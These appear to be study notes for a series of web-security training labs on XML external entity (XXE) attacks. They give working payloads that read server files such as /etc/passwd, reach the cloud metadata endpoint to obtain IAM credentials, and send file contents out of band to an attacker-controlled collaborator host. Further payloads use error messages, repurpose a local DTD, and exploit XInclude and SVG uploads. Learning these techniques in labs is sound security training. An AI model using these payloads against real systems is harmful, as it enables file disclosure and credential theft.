# Lab 1: Exploiting XXE using external entities to retrieve files

**Internal XML entity**: a custom entity defined inside the DTD (Document Type Definition) whose value is declared directly within the XML document.

![[Pasted image 20260814165221.png|700]]

**External XML entity**: a custom entity defined inside the DTD whose value is loaded from an external resource (e.g., local storage/disk or a URL).

![[Pasted image 20260814165649.png]]

- define a custom DTD between the XML declaration and the `<stockCheck>` element: `<!DOCTYPE note [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>`
- replace the `<productId>` value with `&xxe;` to retrieve the contents of `/etc/passwd`

# Lab 2: Exploiting XXE to perform SSRF attacks

- define a custom DTD with a target URL: `<!DOCTYPE note [<!ENTITY xxe SYSTEM "http://169.254.169.254/">]>`
- change `<productId>` to `&xxe;` — the app shows the response
- keep updating the URL step-by-step, adding new path segments from the response, until reaching the endpoint: `<!DOCTYPE note [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/iam/security-credentials/admin">]>`
- get the secret API key

# Lab 3: Blind XXE with out-of-band interaction

- define a custom DTD between the XML declaration and the `<stockCheck>` element: `<!DOCTYPE note [<!ENTITY xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN">]>`
- change `<productId>` to `&xxe;`
- send the request and click "Poll now" in Burp Collaborator to verify the DNS lookup and HTTP request

# Lab 4: Blind XXE with out-of-band interaction via XML parameter entities

The app blocks regular entities (`&xxe;`). To bypass this, we use XML parameter entities with the `%` character, which execute directly inside the DTD without needing `&xxe;` in the XML body.

- define a custom DTD between the XML declaration and the `<stockCheck>` element: `<!DOCTYPE note [<!ENTITY % xxe SYSTEM "http://BURP-COLLABORATOR-SUBDOMAIN"> %xxe; ]>`

**Note:** the `%` inside the entity definition has one space between `%` and `xxe`, and `%xxe;` is called right after it, inside the DTD.

# Lab 5: Exploiting blind XXE to exfiltrate data using a malicious external DTD

Store the following DTD payload in the Exploit Server:

```
<!ENTITY % file SYSTEM "file:///etc/hostname">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://BURP-COLLABORATOR-SUBDOMAIN/?x=%file;'>">
%eval;
%exfil;
```

- inject a custom DTD into the POST request (between the XML declaration and `<stockCheck>`): `<!DOCTYPE stockCheck [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>` (`YOUR-DTD-URL` = Store -> View exploit -> copy the URL)
- send the request, then click "Poll now" in Burp Collaborator to inspect the HTTP interaction and retrieve the hostname

How the DTD works:

- declaring `%file` causes the XML parser to process the `SYSTEM` handler and immediately load `/etc/hostname` into memory
- declaring `%eval` stores a dynamic entity template containing the encoded payload of `%exfil`
- executing `%eval;` forces the XML parser to expand the template, decode `&#x25;` into `%`, and dynamically declare `%exfil`
- executing `%exfil;` causes the XML parser to request the specified URL, sending the file content to Burp Collaborator via the query string

# Lab 6: Exploiting blind XXE to retrieve data via error messages

Store the following DTD payload in the Exploit Server:

```
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'file:///invalid/%file;'>">
%eval;
%exfil;
```

- define a custom DTD between the XML declaration and the `<stockCheck>` element: `<!DOCTYPE note [<!ENTITY % xxe SYSTEM "YOUR-DTD-URL"> %xxe;]>`
- send the request and receive the contents of `/etc/passwd` in the HTTP response

# Lab 7: Exploiting XXE to retrieve data by repurposing a local DTD

The problem:

- **OOB blocked**: the target server cannot make outbound connections to load an external DTD from the attacker's server

  ![[Pasted image 20260904165439.png]]

- **strict XML specification (internal DTD — writing the DTD inside the request directly)**: the XML parser prohibits nesting a parameter entity inside another parameter entity within an internal DTD. If attempted, the parser throws a syntax error immediately without processing the exploit

  ![[Pasted image 20260907171706.png]]

The loophole & solution:

In the XML specification, if a document uses an internal DTD to redefine a parameter entity that's already declared in an existing local external DTD, the parser relaxes the restriction and allows entity nesting.

Steps:

- enumerate common local DTD files on the server (e.g., `/usr/share/yelp/dtd/docbookx.dtd` on Linux)
- check the local DTD source code to find an existing parameter entity name (e.g., `ISOamso`)
- submit a payload that loads the local DTD and redefines `ISOamso` with the error-based XXE payload
- the parser accepts the entity nesting, attempts to load a nonexistent file containing `/etc/passwd` contents, and triggers a parsing error that leaks the sensitive data in the response

![[Pasted image 20260908172806.png]]

- defines `%local_dtd` — an XML parameter entity referencing a local system DTD file (`docbookx.dtd`)
- redefines `%ISOamso` — a parameter entity originally defined inside `docbookx.dtd`, now overridden with our error-based XXE payload to exfiltrate `/etc/passwd`
- calling `%local_dtd;` forces the parser to open `docbookx.dtd` in external-DTD mode (which relaxes the rules and allows entity nesting)
- as the parser reads `docbookx.dtd` and encounters `%ISOamso;`, it injects and expands our redefined payload
- the parser decodes our obfuscated entities, executes the nested entities, and triggers the error response leaking `/etc/passwd`

# Lab 8: Exploiting XInclude to retrieve files

XInclude is an XML standard that allows an XML document to be built from sub-documents. By default, XInclude attempts to parse included files as XML. Since `/etc/passwd` is not valid XML, we must add `parse="text"` to force the parser to treat it as plain text — without this attribute, the parser throws a syntax error when encountering non-XML characters such as `:`.

`<foo xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></foo>`

![[Pasted image 20260910160305.png]]
![[Pasted image 20260910160334.png]]

# Lab 9: Exploiting XXE via image file upload

- prepare a valid SVG image file on the local machine
- post a comment to get the request
- replace the original SVG code generated by the application with the following malicious payload:

  `<?xml version="1.0" standalone="yes"?><!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/hostname" > ]><svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" version="1.1"><text font-size="16" x="0" y="16">&xxe;</text></svg>`

**Note:** since SVG is fundamentally an XML document, the server-side image parser (Apache Batik) processes the injected DOCTYPE entity and renders the sensitive file content onto the image text element.
